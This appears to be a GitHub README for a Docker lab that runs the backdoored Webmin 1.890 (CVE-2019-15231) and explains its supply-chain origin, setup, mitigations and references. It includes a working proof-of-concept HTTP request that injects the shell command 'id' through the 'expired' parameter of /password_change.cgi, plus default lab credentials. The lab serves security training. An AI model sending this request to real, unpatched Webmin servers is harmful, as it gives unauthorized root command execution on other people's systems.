# Webmin 1.890 — Remote Code Execution Lab

\<p align="center">
&#x20; \<img src="images/webmin-lab.png" alt="Webmin 1.890 Vulnerable Lab" width="850">
\</p>

\<p align="center">   \<strong>Intentionally Vulnerable Webmin Environment\</strong> \</p>

\<p align="center">   \<img src="[https://img.shields.io/badge/Webmin-1.890-red?style=for-the-badge](https://img.shields.io/badge/Webmin-1.890-red?style=for-the-badge)">   \<img src="[https://img.shields.io/badge/CVE-2019--15231-critical?style=for-the-badge](https://img.shields.io/badge/CVE-2019--15231-critical?style=for-the-badge)">   \<img src="[https://img.shields.io/badge/Vulnerability-RCE-darkred?style=for-the-badge](https://img.shields.io/badge/Vulnerability-RCE-darkred?style=for-the-badge)">   \<img src="[https://img.shields.io/badge/Docker-Lab-blue?style=for-the-badge&logo=docker](https://img.shields.io/badge/Docker-Lab-blue?style=for-the-badge\&logo=docker)"> \</p>

\<p align="center">   \<strong>Cybersecurity Research | Linux | Docker | Web Exploitation\</strong> \</p>

---

## Overview

This repository provides a deliberately vulnerable environment running **Webmin 1.890**.

The lab is designed for cybersecurity researchers and penetration testers who want to understand and reproduce the historical Webmin backdoor that allowed unauthenticated remote command execution.

Webmin 1.890 was distributed with a malicious modification to its password-changing functionality. The backdoor allowed remote attackers to execute operating system commands with root privileges.

The environment is containerized with Docker to make deployment, testing, and cleanup straightforward.

> **Warning:** This image is intentionally vulnerable and uses default lab credentials. Run it only in an isolated environment. Do not expose it to public networks or production systems.

## Vulnerability Information

| Attribute         | Details                              |
| ----------------- | ------------------------------------ |
| Software          | Webmin                               |
| Version           | 1.890                                |
| CVE               | CVE-2019-15231                       |
| Vulnerability     | Backdoor / Remote Command Execution  |
| Authentication    | Not required for the vulnerable path |
| Impact            | Arbitrary command execution          |
| Execution Context | Root                                 |
| Affected Endpoint | `/password_change.cgi`               |
| Default Port      | `10000`                              |

## Technical Details

### Root Cause

The issue was caused by a malicious modification to the Webmin source code distributed in the official 1.890 release.

According to Webmin's security advisory, the development build server was compromised, and the modified `password_change.cgi` script was included in the released package.

The malicious code introduced a command-execution backdoor into the password-changing functionality.

### Vulnerable Parameter

The affected endpoint is:

`/password_change.cgi`

The backdoor processes the `expired` parameter and passes its value to a shell command through Perl's command-execution mechanism.

The vulnerable behavior can be represented conceptually as:

```perl
qx/$in{'expired'}/
```

Because the parameter is evaluated as a shell command, an attacker can supply an operating system command as its value.

For example:

```text
expired=id
```

The command `id` is executed by the Webmin process.

Since Webmin normally runs with root privileges, successful exploitation can result in root-level command execution.

### Why Webmin 1.890?

Webmin's official advisory explains the affected releases:

- **1.890:** Vulnerable in a default installation.
- **1.900–1.920:** Contained a related backdoor, but exploitation depended on the expired-password functionality being enabled.
- **1.930:** Released with the backdoor removed.

This incident is also an example of a software supply-chain compromise: malicious code was introduced into a software release through a compromised build environment.

## Proof of Concept

The following is a simplified HTTP request demonstrating the vulnerable parameter.

```http
POST /password_change.cgi HTTP/1.1
Host: 127.0.0.1:10000
User-Agent: Mozilla/5.0
Accept: */*
Content-Type: application/x-www-form-urlencoded
Connection: close

expired=id
```

### Expected Result

On the vulnerable Webmin 1.890 installation, the backdoor processes the `expired` value as a shell command.

The command:

```bash
id
```

can be used as a harmless proof of execution to identify the account running the command.

**Note:** The request above is a minimal PoC. A real captured browser request may contain additional headers, cookies, or session information that are not necessary to illustrate the vulnerable parameter.

Never publish real session cookies or authentication tokens.

## Installation & Setup

### Requirements

- Docker Engine
- Docker CLI
- Git

### 1. Clone the Repository

```bash
git clone https://github.com/the0x-pwn/webmin-v1.890.git
```

Move into the project directory:

```bash
cd webmin-v1.890
```

Project structure:

```text
webmin-v1.890/
├── Dockerfile
└── README.md
```

### 2. Build the Docker Image

```bash
docker build -t webmin-1.890 -f Dockerfile .
```

The Dockerfile:

- Uses Ubuntu 20.04 as its base image.
- Installs the required system dependencies.
- Downloads the original `webmin_1.890_all.deb` package.
- Installs Webmin 1.890.
- Configures the lab root password.
- Starts the Webmin service.

The downloaded package is temporarily stored as `/tmp/webmin.deb` during the image build.

### 3. Run the Container

For local-only access, bind the service to localhost:

```bash
docker run -d \
  --name webmin \
  -p 127.0.0.1:10000:10000 \
  webmin-1.890
```

### 4. Verify the Container

Check the running container:

```bash
docker ps
```

View its logs:

```bash
docker logs webmin
```

### 5. Access Webmin

Open:

```text
https://127.0.0.1:10000
```

Default lab credentials:

| Username | Password |
| -------- | -------- |
| root     | labpass  |

Your browser may show a certificate warning because the lab uses a local HTTPS service.

## Managing Credentials

### Change the Root Password

Run:

```bash
docker exec -it webmin \
  /usr/share/webmin/changepass.pl \
  /etc/webmin root NEW_PASSWORD
```

Replace `NEW_PASSWORD` with your preferred password.

Example:

```bash
docker exec -it webmin \
  /usr/share/webmin/changepass.pl \
  /etc/webmin root StrongPassword123
```

This changes the Webmin password for the `root` account.

### About Changing the Username

The `changepass.pl` utility changes passwords; it does not rename accounts.

To create another Webmin administrator, use Webmin's user and access-control configuration.

## Docker Management

Stop the container:

```bash
docker stop webmin
```

Start it again:

```bash
docker start webmin
```

Restart it:

```bash
docker restart webmin
```

View logs:

```bash
docker logs -f webmin
```

Remove the container:

```bash
docker rm -f webmin
```

Remove the image:

```bash
docker rmi webmin-1.890
```

## Learning Objectives

This lab provides practical experience with:

- HTTP request analysis.
- Parameter manipulation.
- CGI application security.
- OS command execution.
- Unauthenticated Remote Code Execution.
- Linux root privileges.
- Software supply-chain compromise.
- Vulnerability reproduction using Docker.
- Web security testing with Burp Suite and Caido.

## Mitigation

For real Webmin installations:

1. Upgrade vulnerable versions to a fixed release.
2. Install software only from trusted sources.
3. Restrict access to the Webmin management interface.
4. Avoid exposing port `10000` directly to the Internet.
5. Review unexpected requests to `password_change.cgi`.
6. Investigate suspicious commands executed by Webmin processes.

Webmin's historical advisory recommends upgrading to version 1.930 or later to address this backdoor.

## References

- [Official Webmin Security Advisory](https://webmin.com/security/)
- [Webmin Source Code](https://github.com/webmin/webmin)
- [Rapid7 — Webmin Backdoor Exploit Documentation](https://github.com/rapid7/metasploit-framework/blob/master/documentation/modules/exploit/linux/http/webmin_backdoor.md)
- [CVE-2019-15231](https://nvd.nist.gov/vuln/detail/CVE-2019-15231)

---

\<p align="center">
&#x20; \<strong>Built for Learning. Designed for Research.\</strong>
\</p>

\<p align="center">
&#x20; \<sub>Use responsibly. Only test systems you own or have explicit authorization to assess.\</sub>
\</p>
